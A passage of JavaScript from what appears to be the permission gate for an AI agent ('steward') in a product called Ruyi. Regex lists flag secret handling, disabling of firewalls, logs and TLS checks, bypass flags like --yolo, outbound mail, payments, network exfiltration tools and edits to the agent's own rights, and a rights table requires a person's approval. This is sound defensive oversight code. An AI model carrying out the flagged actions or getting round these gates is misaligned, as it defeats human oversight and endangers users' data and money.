    /\b(?:gh|glab)\s+api\b(?=[^\n;&|]{0,300}?\s(?:-X|--method)[\s=]*["']?(?:put|post|patch)\b|[^\n;&|]{0,300}?\s(?:-f|-F|--field|--raw-field|--input)\b)[^\n;&|]{0,300}?\/(?:collaborators|keys|secrets|protection|permissions|members|memberships)\b/i, /(?:^|[\s"'(])env:(?:[\\/*\s"')|]|$)/i, /\bgetenvironmentvariables?\b/i,
    /\s--?(?:password|passwd|pwd|token|api-?key|secret|auth-?token|access-?key)(?:[=:\s]|$)/i, /\b(?:private-token|x-auth-token|x-access-token)\b/i, /(?:^|[?&\s"'{,])(?:password|passwd|client_secret|access_token|refresh_token)["']?\s*[=:]\s*["']?[^\s"'&,}]/i,
    /[?&](?:api_?key|token|secret|sig|signature)=[^\s"'&]/i, /"(?:api_?key|token|secret|pass)"\s*:\s*"[^"]/i,
    /\bcurl(?:\.exe)?\b[^\n;&|]{0,400}?\s(?:-[a-zA-Z]{0,6}u|--(?:proxy-)?user)[\s=]*["']?[^\s"'-]/, /\bauthorization['"]?\s*[:=]\s*['"]?(?:bearer|basic|token)\b/i, /\b(?:x-)?api-?key['"]?\s*[:=]/i, /https?:\/\/[^\s/:@'"]{1,80}:[^\s/@'"]{1,200}@/i,
  ],
  guard: [
    /\b(?:set|new|remove|disable|enable)-netfirewall\w*/i, /\b(?:ufw|firewall-cmd|iptables|setenforce|auditctl|spctl|csrutil)\b/i, /\b(?:disable|suspend)-bitlocker\b/i, /\bmanage-bde\b/i, /\bdisable-windowsoptionalfeature\b/i,
    /\bremove-mppreference\b/i, /\bauditpol\b/i, /\bwevtutil\b[^\n;&|]{0,40}?\s(?:cl|clear-log|sl)\b/i, /\bclear-eventlog\b/i, /\b(?:icacls|cacls)\b[^\n;&|]{0,200}?\s\/(?:grant|reset|setowner)/i, /\btakeown\b/i, /\bset-acl\b/i, /\bchmod\b[^\n;&|]{0,80}?\s(?:-R\s+)?[0-7]?777\b/i,
    /\bsslverify\b['"]?[\s=:]+['"]?(?:false|0)\b/i, /\bstrict-ssl\b[\s=]+(?:false|0)\b/i, /\bNODE_TLS_REJECT_UNAUTHORIZED\b/i, /\bGIT_SSL_NO_VERIFY\b/i, /\bservercertificatevalidationcallback\b/i, /\bskipcertificatecheck\b/i, /\bcurl(?:\.exe)?\b[^\n;&|]{0,300}?\s(?:-[a-zA-Z]{0,8}k[a-zA-Z]{0,8}|--insecure)(?=\s|$)/,
    /\s--dangerously-[\w-]+/i, /\bunblock-file\b/i, /\bbypasspermissions\b/i, /\s--yolo(?![\w-])/i, /\bdanger-full-access\b/i, /\bgh(?:\.exe)?["']?\s+(?:pr\s+merge\b[^\n;&|]{0,200}?\s--admin\b|workflow\s+disable\b)/i,
    /\brejectunauthorized["']?\s*[:=]\s*(?:false|0)\b/i, /\bverify\s*=\s*false\b/i, /\b_create_unverified_context\b|\bcert_none\b/i, /\btrusted-host\b/i, /\s--no-check-certificate\b/i, /\bstricthostkeychecking[\s=]+["']?no\b/i,
    /\bcore\.hookspath(?:\s*=|\s+["']?(?:\/dev\/null|nul\b|["'](?:\s|$)))/i, /\s--unset(?:-all)?\s+["']?core\.hookspath\b/i, /\b(?:husky|lefthook)["']?\s*=\s*["']?0\b/i, /\bhusky_skip_hooks\b/i, /\bskip=\S+\s+git\s+commit\b/i, /\b(?:rm|del|erase|remove-item|ri|unlink|mv|move-item|ren|rename-item)\b[^\n;&|]{0,200}?\.git[\\/]+hooks\b/i,
    /\b(?:stop-service|spsv|net1?(?:\.exe)?\s+stop|sc(?:\.exe)?\s+stop)\b[^\n;&|]{0,80}?\b(?:windefend|mpssvc|wscsvc|securityhealthservice|sense|wdnissvc|bfe|eventlog)\b/i, /\benable-psremoting\b/i, /\s-verb[\s:]+["']?runas\b/i, /(?:^|[\n;&|(]\s*)(?:sudo|gsudo|runas|psexec(?:64)?)(?:\.exe)?\s+\S/i,
  ],
  skips: [/\s--no-verify(?![\w-])/i, /\bgit\b[^\n;&|]{0,80}?\s-c\s*["']?alias\./i, /\bgit\b[^\n;&|]{0,80}?\scommit\b[^\n;&|]{0,200}?\s-[aeipqsvo]*n[a-zA-Z]*(?=[\s"';&|)]|$)/],
  mail: [
    /\boutlook\.application\b/i, /\bsmtplib\b/i, /\bsmtps?:\/\//i, /--mail-rcpt\b/i, /\bgit\b[^\n;&|]{0,80}?\ssend-email\b/i, /(?:^|[\n;&|(]\s*)(?:mutt|neomutt|msmtp|swaks|blat|sendemail)\b/i, /\bnet\.mail\b/i,
    /(?:require\s*\(|from|import\s*\(?)\s*["']nodemailer\b/i, /\byagmail\s*\./i, /(?:^|[\n;&|({]\s*)send-\w*mail\w*(?![\w.:-])/i, /(?:^|[\n;&|({]\s*)(?:start|start-process|saps|explorer(?:\.exe)?|xdg-open|open|ii|invoke-item)\b[^\n;&|]{0,80}?\bmailto:/i,
    /\b(?:api\.(?:eu\.)?sendgrid\.com|api\.resend\.com|api\.mailgun\.net|api\.postmarkapp\.com|api\.brevo\.com)\b/i, /\/sendmail\b/i, /\bses(?:v2)?\s+send-\w*email\b/i, /(?:\b(?:python[\d.]*|py|node|tsx|pwsh|powershell|bash|sh|ruby|php)(?:\.exe)?\s+(?:-\S+\s+)*|(?:^|[\n;&|(]\s*)(?:&\s*)?)["']?(?:[\w.-]*[\\/])*send[_-]?(?:e-?)?mails?(?:[_-]\w+)*\.(?:py|m?js|ts|ps1|sh|bat|cmd)\b/i,
  ],
  pay: [
    /\bapi\.stripe\.com\b/i, /\b(?:openapi|api)\.alipay\.com\b/i, /\bapi\.mch\.weixin\.qq\.com\b/i, /\bregister-domain\b/i, /\bgh\s+sponsors\b/i, /\bapi(?:-m)?\.(?:sandbox\.)?paypal\.com\b/i, /\bstripe\s+(?:charges|payment_intents|refunds|payouts|transfers|subscriptions|invoices)\s+(?:create|confirm|capture|pay|cancel|update)\b/i,
  ],
  self: [/\bx-wcw-token\b/i, /\bwcw_(?:port|token)\b/i, /\bsteward(?:rights(?:off)?|exemptdelegation|enabled)v1\b/i, /\bstewardautoactions\b/i, /(?:localhost|127\.0\.0\.1|\[::1\])(?::\S{1,20}?)?\/api\/(?:bootstrap|steward|interventions?)\b/i],
}).map(([what, patterns]) => Object.freeze({ what, patterns: Object.freeze(patterns) })));
const STEWARD_PERSONS_OWN_SAY = Object.freeze({ gone: '这一步做了就找不回来', secret: '这一步碰到密码、密钥或账号', guard: '这一步会关掉或绕开一道保护', mail: '这一步会用用户的名义发出去', pay: '这一步会动到钱', self: '这一步会动到如意自己的设置或权限' });
// A connector works in another place than the folder of the thread: what it takes away nobody brings back from here. Its name is all there is to go by, one word after the other.
// Words to a person are his own to send. What only puts a thing somewhere (an issue, a page, a post) is "sending out": in a thread that has read nothing from outside it goes as it always did.
const STEWARD_CONNECTOR_READS = /^(?:get|list|read|search|fetch|find|count|describe|query|view|show|lookup)(?:_|$)/;
const STEWARD_PERSONS_OWN_TOOLS = Object.freeze([
  ['gone', /(?:^|_)(?:delete|remove|erase|destroy|purge|(?<!and_)drop|trash|empty|revoke|unshare|deactivate|archive|terminate|wipe|truncate|flush(?:all|db)?|unpublish)(?:_|$)|(?:^|_)(?:cancel_(?:\w+_)?(?:events?|meetings?|orders?|bookings?|reservations?|appointments?|subscriptions?)|reset_(?:\w+_)?(?:branch|database|db|project|repo(?:sitory)?)|(?:create|publish)_(?:\w+_)?(?:release|package|extension|crate|gem))$/, false],
  ['secret', /(?:^|_)(?:passwords?|passphrase|secrets?|credentials?|api_?keys?|access_?keys?|private_?keys?|otp|totp|[2m]fa|log_?in|sign_?(?:in|up)|(?:create|get|issue|rotate|generate|reveal|list)_(?:\w+_)?tokens?)(?:_|$)/, false],
  ['guard', /(?:^|_)(?:unlock|disarm)(?:_|$)/, true],
  ['secret', /(?:^|_)(?:permissions?|collaborators?|invite|protection|share)(?:_|$)|(?:^|_)(?:create|add|update|set|disable|enable)_(?:\w+_)?(?:users?|members?|roles?|accounts?)(?:_to_\w+)?$/, true],
  ['pay', /^(?:sell|book|reserve|rent|order(?!_by)|tip|bid|request_ride|hire)(?:_|$)|(?:^|_)(?:(?<!(?:git|svn|hg|file|branch|ref)_)check_?out(?!_(?:branch|file|ref|commit|tag|revision))|refund|charge|payout|payment|buy|purchase|subscribe|donate|withdraw|deposit|swap(?=$|_(?:tokens?|coins?|currenc))|(?:place|submit|create|make|confirm|execute)_(?:\w+_)?(?:orders?|trades?|bid|transaction|subscription|invoice)|(?:orders?|trades?)_(?:create|place|submit|confirm|execute))(?:_|$)/, true],
  ['mail', /(?:^|_)(?:message(?!_(?:box|count|format|template|history|id|log))|dm|reply|tweet|retweet|broadcast|(?:make|place|create|start|phone)_call)(?:_|$)|^call$/, true],
]);
// On these servers a bare "publish" is a package, and everything but a list of names is a password.
const STEWARD_PACKAGE_SERVERS = /(?:^|__)(?:npm|pnpm|pypi|crates|cargo|nuget|rubygems|vsce|maven)(?:[-_]\w+)*?__/i, STEWARD_KEY_SERVERS = /(?:^|__)(?:1password|onepassword|bitwarden|lastpass|keepass\w*|dashlane|keychain|hashicorp_vault)(?:[-_]\w+)*?__/i;
const STEWARD_CODE_SERVERS = /(?:^|__)(?:git|svn|hg|p4|perforce|figma|github|gitlab|gitea)(?:[-_]\w+)*?__/i;
const stewardWordsOfName = name => String(name || '').replace(/([a-z0-9])([A-Z])/g, '$1_$2').replace(/[-\s.]+/g, '_').toLowerCase();
const STEWARD_SECRET_KEY_RE = /(?:^|_)(?:password|passwd|pwd|secret|client_?secret|api_?key|access_?key|private_?key|(?:access|auth|refresh|bot)_?token|credentials?|authorization|cookie)$|^(?:token|pass)$/;
const STEWARD_PATH_KEY_RE = /^(?:path|paths|file|files|file_?path|file_?name|notebook_path|src|dest|dst|source|target|to|from|destdir|dest_?path|output|output_?path|items)$/i;
function stewardHasSecretField(value, deep, depth = 0) {
  if (!value || typeof value !== 'object' || depth > 6) return false;
  if (deep && typeof value.name === 'string' && value.value && STEWARD_SECRET_KEY_RE.test(stewardWordsOfName(value.name))) return true;   // {name:'Authorization', value:'…'}
  return Object.entries(value).some(([key, one]) => (!Array.isArray(value) && one != null && one !== '' && one !== false && STEWARD_SECRET_KEY_RE.test(stewardWordsOfName(key))) || deep && stewardHasSecretField(one, deep, depth + 1));
}
// What only speaks of such a thing does not count: the message of a commit (and below, the title and the text of a pull request), in quotes or as a block of text that nothing is filled into.
function stewardWithoutMessage(text) {
  text = text.replace(/(\bgit\b[^\n;&|]{0,120}?\bcommit\b[^\n;&|]{0,200}?)"?\$\(\s*cat\s+<<-?\s*(['"])(\w+)\2[^\n]*\n[\s\S]*?\n\s*\3\s*\)"?/gi, '$1 ')
    .replace(/(\bgit\b[^\n;&|]{0,120}?\bcommit\b[^\n;&|]{0,200}?)<<-?\s*(['"])(\w+)\2[^\n]*\n[\s\S]*?\n\s*\3(?=\s|$)/gi, '$1 ')
    .replace(/(\bgit\b[^\n;&|]{0,120}?\bcommit\b[^\n;&|]{0,200}?)@(?:'\r?\n[\s\S]*?\r?\n'@|"\r?\n[^$`]*?\r?\n"@)/gi, '$1 ');
  for (let i = 0, before = ''; i < 6 && before !== text; i++) {   // -m once more for each paragraph
    before = text; text = text.replace(/(\bgit\b[^\n;&|]{0,120}?\b(?:commit|tag|notes|stash)\b[^\n;&|]{0,200}?\s(?:-[a-z]{0,4}m|--message)[\s=]*)(?:"(?:[^"\\`$]|\\.)*"|'[^']*')/gi, '$1');
  }
  return stewardWithoutTitles(text);
}
// The same for the title and the text of a pull request, an issue or a release. What the shell would fill in there ($, a backtick) is still looked at.
const STEWARD_TITLED = '\\b(?:gh|glab)(?:\\.exe)?\\s+(?:pr|mr|issue|release)\\s+(?:create|new|edit|comment|review|close|merge)\\b', STEWARD_TITLE_OF = '\\s(?:--(?:body|notes|title|description|comment|subject)|-[btnc])[\\s=]*';
const STEWARD_TITLES = Object.freeze(['"?\\$\\(\\s*cat\\s+<<-?\\s*([\'"])(\\w+)\\2[^\\n]*\\n[\\s\\S]*?\\n\\s*\\3\\s*\\)"?', "@'\\r?\\n[\\s\\S]*?\\r?\\n'@", '"(?:[^"\\\\@T@$]|\\\\.)+"', "'[^']+'"]
  .map(words => new RegExp('(' + STEWARD_TITLED + '(?:[^\\n;&|"\']|"[^"\\n]*"|\'[^\'\\n]*\'){0,400}?' + STEWARD_TITLE_OF + ')' + words.replace('@T@', '\x60'), 'gi')));
function stewardWithoutTitles(text) {
  for (let i = 0, before = ''; i < 6 && before !== text; i++) { before = text; for (const words of STEWARD_TITLES) text = text.replace(words, '$1'); }
  return text;
}
// A database in a file of its own is a file of the folder like any other.
function stewardWithoutLocalData(text) {
  if (/\b(?:import|from)\s+sqlite3\b|\brequire\s*\(\s*["'](?:better-)?sqlite3["']/.test(text) && !/\b(?:psycopg\w*|pymysql|mysql\w*|sqlalchemy|pyodbc|pymongo|asyncpg|psql|sqlcmd)\b/i.test(text)) return text.replace(/\b(?:drop|truncate|delete)\s+(?=from|table|schema)/gi, '');
  return text.replace(/(^|[\n;&|(]\s*)sqlite3(?:\.exe)?\s(?:"[^"\n]*"|'[^'\n]*'|[^\n;&|"'])*/gi, '$1 ');
}
// For the names of files: a line for the list of files to leave out, a look whether a file is there, a fresh .env made from the example beside it, and an --env-file that a program reads.
function stewardWithoutNames(text) {
  return text.split(/(\r?\n|;|&)/).map(said => (/^\s*(?:(?:echo|printf|write-output)\s[^$`(#]*>>?\s*|(?:add-content|ac)\s[^$`(#]*)["']?[\w./\\-]*\.(?:git|docker|npm|eslint)ignore["']?[^$`(#]*$/i.test(said) ? '' : said)).join('')
    .replace(/\b(?:cp|copy|cpi|copy-item)\b(?:\s+-(?:\w+))*\s+["']?[^\s"']*\.env\.(?:example|sample|template|dist)["']?\s+(?:-destination\s+)?["']?[^\s"']*\.env["']?(?=[\s)}]|$)/gi, '')
    .replace(/\btest-path\s+(?:-\w+\s+)?["']?[^\s"')|;&]+["']?|(?:\[\s+|\btest\s+)(?:!\s+)?-[efs]\s+["']?[^\s"'\];&|]+["']?|\s--env-file[\s=]+["']?[^\s"';&|]+["']?/gi, ' ');
}
// '' or what stands above, for a call that waits for a yes. A file tool counts by the places it names: its content is what the file is to hold, not a command.
function stewardPersonsOwn(toolName, input, tier) {
  const places = value => Array.isArray(value) ? value.map(one => typeof one === 'string' ? one : places(one)) : value && typeof value === 'object' ? Object.entries(value).filter(([key]) => STEWARD_PATH_KEY_RE.test(key)).map(([, one]) => typeof one === 'string' ? one : places(one)) : [];
  for (const call of stewardExemptCallTree(toolName, input).leaves) {
    const name = String(call.name || ''), bare = stewardExemptBareName(name);
    if (stewardIsConnector(name)) {
      const words = stewardWordsOfName(bare), own = STEWARD_PERSONS_OWN_TOOLS.find(([what, pattern, acts]) => pattern.test(words) && !(acts && STEWARD_CONNECTOR_READS.test(words)) && !(what === 'pay' && /check_?out/.test(words) && STEWARD_CODE_SERVERS.test(name)));
      if (own) return own[0];
      if (/(?:^|_)push(?:_|$)/.test(words) && (call.input?.force === true || call.input?.force_push === true)) return 'gone';
      if (/(?:^|_)(?:update|edit|set|create|fork|add)_/.test(words) && (call.input?.private === false || call.input?.public === true || call.input?.visibility === 'public')) return 'secret';   // it opens something to everybody
      if (STEWARD_PACKAGE_SERVERS.test(name) && /(?:^|_)publish(?:_|$)/.test(words)) return 'gone';
      if (STEWARD_KEY_SERVERS.test(name) && !/^list(?:_|$)/.test(words)) return 'secret';
    }
    if (STEWARD_AUTO_ASK_PROSE_TOOLS.includes(bare)) continue;   // a task for a helper is written in words, and every step of the helper comes to a gate of its own
    const paths = ['read', 'edit'].includes(String(tier || '')) || STEWARD_EXEMPT_PAYLOAD_TOOLS.includes(bare);
    if (stewardHasSecretField(call.input, !paths)) return 'secret';
    if (stewardIsConnector(name) && ['attendees', 'guests', 'participants', 'invitees'].some(key => call.input?.[key]?.length > 0)) return 'mail';   // an invitation goes to each of them
    if (bare === 'http_request' && /^delete$/i.test(String(call.input?.method || '').trim()) && /\/repos\/[\w.-]+\/[\w.-]+\/?\s*$/i.test(String(call.input?.url || ''))) return 'gone';   // the same as by curl above
    if (bare === 'http_request' && /\/git\/refs\//i.test(String(call.input?.url || '')) && /\bforce\b["'\s:=]+true\b/i.test(JSON.stringify(call.input?.body ?? ''))) return 'gone';
    if (!paths && StewardHooks.ownServer?.(stewardExemptInputText(call.input).slice(0, STEWARD_EXEMPT_INPUT_CHARS))) return 'self';   // 13g: an address of Ruyi itself
    const said = stewardWithoutLocalData(stewardWithoutMessage(stewardExemptInputText(paths ? places(call.input) : stewardExemptCommandInput(call.input)).slice(0, STEWARD_EXEMPT_INPUT_CHARS))); if (!said.trim()) continue;
    const texts = paths || stewardExemptNonShellCode(call.input) ? [said] : stewardShellToolDialects(name).map(dialect => stewardShellBlankInert(said, dialect));
    const found = STEWARD_PERSONS_OWN.find(one => (one.what === 'files' ? [paths ? said : stewardWithoutNames(said)] : paths ? [] : one.what === 'skips' ? [said] : texts).some(text => one.patterns.some(pattern => pattern.test(text))));
    if (found) return { files: 'secret', skips: 'guard' }[found.what] || found.what;
  }
  return '';
}
function stewardIsConnector(name) { return String(name).includes('__') && !String(name).startsWith('mcp__ruyi__'); }
// At 'free', once the thread or he himself has heard something from outside: does this step leave the computer, in a way that the groups above do not know? By its shape: an
// address, another computer, a library that speaks to one, the program of a service with more than a look, a script that says so by its name. Then the person decides.
const STEWARD_GOES_OUT = Object.freeze([
  /\b(?:https?|wss?|ftps?|sftp|ssh|mailto|s3|gs):(?:\/\/)?(?!\/{0,2}(?:localhost|127\.0\.0\.1|\[::1\])(?:[:/\s"']|$))[^\s"']/i, /(?:^|[\s"'=(,])(?:\\\\|\/\/)(?![?.]\\)[\w.-]+[\\/]/, /\s-computername\b/i, /\b(?:new|enter)-pssession\b/i, /\bnew-psdrive\b/i, /\bnet\s+use\b/i, /\bsmbclient\b/i,
  /\b(?:curl|wget|iwr|irm|invoke-(?:webrequest|restmethod)|start-bitstransfer|bitsadmin|nc|ncat|telnet|nslookup|dig|resolve-dnsname|test-netconnection)(?:\.exe)?\s/i,
  /\b(?:requests|httpx|aiohttp|urllib\d?|socket|paramiko|ftplib|axios)\s*\.|\bfetch\s*\(|\b(?:webclient|httpclient|tcpclient)\b/i,
  /\b(?:gh|glab)(?:\.exe)?\s+(?!(?:(?:pr|issue|run|repo|release|gist|workflow|label|mr)\s+)?(?:view|list|status|diff|checks|watch|ls|search|help|version)\b|--(?:version|help)\b|auth\s+status\b)\S/i,
  /\b(?:kubectl|helm)(?:\.exe)?\s+(?!(?:get|describe|logs|top|explain|version|config|list|status|help|lint|template|show)\b|--)\S/i, /\b(?:docker|podman)(?:\.exe)?\s+(?:push|login|context|-H|--host)\b/i,
  /\b(?:aws|az|gcloud|gsutil|azcopy|rclone|rsync|scp|sftp|ftp|ssh|terraform|tofu|pulumi|vercel|netlify|firebase|wrangler|heroku|flyctl|supabase|doctl|serverless|surge|ngrok|cloudflared|croc|wormhole)(?:\.exe|\.cmd)?\s+(?!--?(?:version|help)\b)\S/i,
  /(?:^|[\n;&|(]\s*)(?!git(?:\.exe)?\s+(?:stash|log|diff|show|branch|checkout|switch|merge|rebase|tag)\b)[^\n;&|"'#]{0,200}?\s(?:push|publish|deploy|dcommit|send-pack)(?![\w:./\\=-])/i, /\b(?:npm|pnpm|yarn|bun)\s+(?:run\s+)?(?:release|push)(?![\w:./-])/i, /\b(?:semantic-release|gh-pages|release-it)\b/i,
  /\bsvn\s+(?:commit|ci|import)\b/i, /\bgit\b[^\n;&|]{0,120}?\sremote\s+(?:add|set-url)\b/i,
  /\b(?:npm|pnpm|yarn|bun|make|just|gulp|rake|mvn|gradlew?)(?:\.cmd)?\s+(?:[\w:.=-]+\s+){0,3}?[\w:.-]*(?:deploy|publish|upload)/i, /(?:^|[\s\\/])(?:deploy|publish|upload)[\w-]*\.(?:sh|ps1|py|m?js|bat|cmd)\b/i,
]);
// A program that a page has named and that is fetched to run here. What the project itself asks for (`npm ci`, `npm install`) is none of it.
const STEWARD_TAKES_IN = /\b(?:npm|pnpm|yarn|bun)(?:\.cmd)?\s+(?:i|install|add|dlx|create)\s+(?:--?[\w=:-]+\s+)*[^\s;&|<>-]|\bnpx(?:\.cmd)?\s+(?:-y|--yes)\b|\b(?:uvx|bunx|pipx)\s+\S|\b(?:cargo|go|gem|brew|conda|mamba)\s+install\s+(?:--?[\w=-]+\s+)*[^\s;&|-]|\b(?:uv|poetry|cargo)\s+add\s+\S|\buv\s+pip\s+install\s+\S|\bdotnet\s+(?:add\s+(?:\S+\s+)?package|tool\s+install)\s+\S|\bcode(?:\.cmd)?\s+--install-extension\b/i;
// Asked only where the steward does not say yes at 'usual' (13l). A click of the desktop control is among it: it may press a "Send".
function stewardGoesOut(toolName, input, tier) {
  return stewardExemptCallTree(toolName, input).leaves.some(call => {
    const name = String(call.name || ''), bare = stewardExemptBareName(name);
    if (/ai-computer-control__/.test(name) && !/^(?:run_command|fetch)$/.test(bare)) return tier !== 'read';
    if (bare === 'keyboard_send_keys') return true;
    if (stewardIsConnector(name) && !/ai-computer-control__/.test(name)) return tier !== 'read';
    if (['read', 'edit'].includes(String(tier || '')) || STEWARD_EXEMPT_PAYLOAD_TOOLS.includes(bare)) return false;
    const said = stewardExemptInputText(stewardExemptCommandInput(call.input)).slice(0, STEWARD_EXEMPT_INPUT_CHARS);
    return bare === 'browser_open' || stewardShellToolDialects(name).some(dialect => { const text = stewardShellBlankInert(said, dialect); return STEWARD_GOES_OUT.some(pattern => pattern.test(text)) || STEWARD_TAKES_IN.test(text); });
  });
}

// ── 4.0: how far the steward may go, one setting (stewardRightsV1) with three levels ─────────────────────────────
// The table that the settings page shows (stewardRightsShown, 13g GET /api/steward/rights), and the only place from which stewardRight below reads a
// decision. One line for each kind of act, one word for each level (careful, usual, free). The words of each cell stand in the locales as
// settings.steward.rights.<act>.<word>; unit/steward-free-hand.test.js asks the real gates whether every cell is true.
//   do      he does it                                    ask     he asks first                       never   not possible
//   grounds only with grounds, or when it is only about how (13k stewardAnswerGate)                   rules   by the rules of the thread's own level (13l)
//   auto    a thread at 'auto' by himself, others when the person says so (13k)                       listed  by himself, only folders that are registered
//   small   the harmless ones by himself, the others when the person says so (STEWARD_CONFIG_TIER_*)  told    does it and tells afterwards
//   said    when the person asked for it                  lasting, undo   what still asks after he has read something from outside (13g)
//   outward, danger   what still asks when the thread has read something from outside (13l); danger: in a thread that does not run at 'auto' everything that stops there asks, too;
//                     risky, riskyPlan: the two while the steward may not say yes to such steps at all
// 'free' is never stricter than 'usual', in no cell and no state: what he does by himself at 'usual' he does at 'free' (unit/steward-rights-never-stricter.test.js).
const STEWARD_RIGHTS = Object.freeze(Object.fromEntries(Object.entries({
  said: ['do', 'do', 'do'],                  // the person says so: open a thread, pass words on, stop, try again
  carry: ['ask', 'do', 'do'],                // the person is away: try a failed one again, go on with unfinished work, open or feed a thread
  answer: ['ask', 'grounds', 'do'],          // the person is away: answer what a thread asks
  allow: ['ask', 'rules', 'do'],             // say yes for the person to a change of files or a command
  model: ['ask', 'never', 'do'],             // give a thread another model
  memory: ['ask', 'said', 'do'],             // choose the memories of a thread (13k1 stewardMemoryNeedsPerson)
  shelve: ['ask', 'never', 'do'],            // put a thread away, or into another task
  own: ['never', 'never', 'do'],             // change files and run commands himself, without a thread
  folder: ['ask', 'auto', 'listed'],         // give a thread another folder
  settings: ['ask', 'small', 'told'],        // change the settings of Ruyi
  widen: ['ask', 'said', 'said'],            // let a thread do more than now
  read: ['ask', 'lasting', 'undo'],          // no act: what holds for all of them once he has read a web page or a file from outside in this turn
  heard: ['ask', 'outward', 'danger'],       // no act: what a thread asks for after it has read something from outside
}).map(([act, words]) => [act, Object.freeze(words)])));
const STEWARD_RIGHTS_NOTES = Object.freeze(['read', 'heard']), STEWARD_RIGHTS_NEW = Object.freeze(['model', 'memory', 'shelve', 'own']);   // a new line is shown once a tool stands on it
// What goes to the person each time, at every level, in the order of the page (settings.steward.rights.always.<name>). Where it is stopped:
//   gone      cannot be brought back: the floor of the groups above (format, registry, shutdown, a forced push), stewardPersonsOwn 'gone', a deletion outside the folder of the thread (13l)
//   mail      the floor of 'outbound_send' and the names of the tools that send (stewardExemptToolNameHit)
//   pay       stewardPaidSubmissionReason, and the names of the tools that pay
//   secret    stewardPersonsOwn 'secret' and 'guard', the data folder of Ruyi, the settings that are forbidden for him
//   unread    a command that hides what it runs, or is longer than what was looked through (13l)
//   self      his own rights (06k), his switches, a thread that asks nothing any more (13k)
//   schedule  a new task, a deleted one, one started out of turn, while the person is away (13t)
const STEWARD_RIGHTS_ALWAYS = Object.freeze(['gone', 'mail', 'pay', 'secret', 'unread', 'self', 'schedule']);
function stewardRightsLevel(config) {
  const level = config && config.stewardRightsV1;
  return STEWARD_RIGHTS_LEVELS.includes(level) ? level : 'usual';
}
// May he do this now? 'do' | 'ask' | 'never', and at 'usual' 'rules': what held before there was a choice decides on, where it stands
// (stewardMayAct, STEWARD_RUN_TIGHTENING, STEWARD_TAINT_GATED_TOOLS, stewardExemptDelegationVerdict, stewardConfigTierFor).
// The facts come from the program, never from the model or from anything he has read. What is not known counts against him:
//   pressed     the person pressed the button for exactly this
//   said        the person asked for exactly this in this message, checked by the server (13p1). That check says no in a turn that has read something from outside
//   present     the person has just spoken to him (trigger 'user')
//   held        the person stopped it, looks after it alone, or it was agreed to leave it (06i stewardStoppedTarget, stewardWatch false, 13o1)
//   viewing     the person has this question open
//   tainted     he has read something from outside in this turn (13j)
//   undoable    it can be taken back afterwards and does not stay for good (13g stewardUndoable): goes on at 'free' also after something from outside
//   always      one of STEWARD_RIGHTS_ALWAYS: needs the person's yes each time, at every level
function stewardRight(act, level, facts) {
  const f = facts && typeof facts === 'object' ? facts : {}, at = STEWARD_RIGHTS_LEVELS.indexOf(level);
  const words = !STEWARD_RIGHTS_NOTES.includes(act) && Object.hasOwn(STEWARD_RIGHTS, act) ? STEWARD_RIGHTS[act] : null;
  if (!words || at < 0) return 'ask';
  if (words[at] === 'never') return 'never';
  if (f.pressed === true) return 'do';
  if (f.always) return 'ask';
  if ((f.held || f.viewing) && f.said !== true) return 'ask';
  if (level === 'usual') return 'rules';
  const word = act === 'said' || act === 'carry' ? STEWARD_RIGHTS[f.present === true ? 'said' : 'carry'][at] : words[at];
  if (level === 'careful') return word === 'do' && !f.tainted ? 'do' : 'ask';
  return word === 'said' && f.said !== true || f.tainted && f.undoable !== true ? 'ask' : 'do';
}
// The single switches as they count now. careful: all off. usual: as they are. free: on, except those the person has switched off since choosing it.
function stewardSwitches(config, level = stewardRightsLevel(config)) {
  const c = config && typeof config === 'object' ? config : {};
  if (level === 'usual') return { ...Object(c.stewardAutoActions), stewardExemptDelegationV1: c.stewardExemptDelegationV1 === true };
  const off = level === 'careful' ? STEWARD_RIGHTS_SWITCHES : stewardRightsLevel(c) === 'free' ? Object(c.stewardRightsOffV1) : [];
  return Object.fromEntries(STEWARD_RIGHTS_SWITCHES.map(name => [name, Array.isArray(off) && !off.includes(name)]));
}
// The table as it is true now: a switch that is off changes the cell that stands for it. tools: what the tools of this version can do (13g STEWARD_TOOL_ACTS).
function stewardRightsShown(config, acts) {
  const rows = Object.entries(STEWARD_RIGHTS).filter(([act]) => !STEWARD_RIGHTS_NEW.includes(act) || acts.includes(act)).map(([act, words]) => ({ act, words: words.map((word, i) => {
    const on = stewardSwitches(config, STEWARD_RIGHTS_LEVELS[i]);
    if (word === 'ask') return word;
    if (act === 'answer' && on.answer !== true) return 'ask';
    if (act === 'allow' && on.stewardExemptDelegationV1 !== true) return word === 'do' ? 'mild' : 'mildRules';
    if (act === 'heard' && on.stewardExemptDelegationV1 !== true) return word === 'outward' ? 'risky' : 'riskyPlan';
    const kept = act === 'carry' ? ['retry', 'resume', 'continueUnfinished'].filter(name => on[name] !== false).length : 3;   // resume null: it wakes the thread (13p)
    return kept === 3 ? word : kept ? 'some' : 'ask';
  }) }));
  const level = stewardRightsLevel(config);
  return { level, levels: [...STEWARD_RIGHTS_LEVELS], rows, always: [...STEWARD_RIGHTS_ALWAYS], switches: stewardSwitches(config, level) };
}
// Which switches count as switched off at 'free' after a change of the settings (06k). Choosing 'free' begins with none; a switch that is said to be
// off in the same change, or later, is off, also when it was off already. The switches themselves are stored as always and count again at 'usual'.
function stewardSwitchesOff(patch, current, level) {
  if (level !== 'free') return [];
  const off = new Set(stewardRightsLevel(current) === 'free' && Array.isArray(current.stewardRightsOffV1) ? current.stewardRightsOffV1 : []);
  const told = { ...Object(patch && patch.stewardAutoActions), ...(Object.hasOwn(Object(patch), 'stewardExemptDelegationV1') ? { stewardExemptDelegationV1: patch.stewardExemptDelegationV1 } : {}) };
  for (const name of STEWARD_RIGHTS_SWITCHES) if (Object.hasOwn(told, name)) { if (told[name] === false) off.add(name); else off.delete(name); }
  return STEWARD_RIGHTS_SWITCHES.filter(name => off.has(name));
}

// 委托书(§3.5「委派」/§11.1 第 9 项)。中和与 stewardSanitizeText 同源,区别只有一条:保留换行
// (委托书补充是多行结构化文本,折行会毁掉可读性)。尖括号 -> 全角尖括号,防伪造围栏标记(128f 起不再是方括号,理由见上)。
function stewardSanitizeBlock(value) {
  if (value == null) return '';
  return String(value).replace(/\r\n?/g, '\n').replace(/</g, STEWARD_NEUTRAL_LT).replace(/>/g, STEWARD_NEUTRAL_GT);
}

const STEWARD_BRIEF_LIMITS = Object.freeze({ supplementChars: 16000 });
const STEWARD_BRIEF_OPEN = '<steward-brief added-by="steward">';
const STEWARD_BRIEF_CLOSE = '</steward-brief>';
// 原话在前,管家的补充另成一块(定时任务由管家安排时的 note 用它)。
function stewardComposeRelay(words, note) {
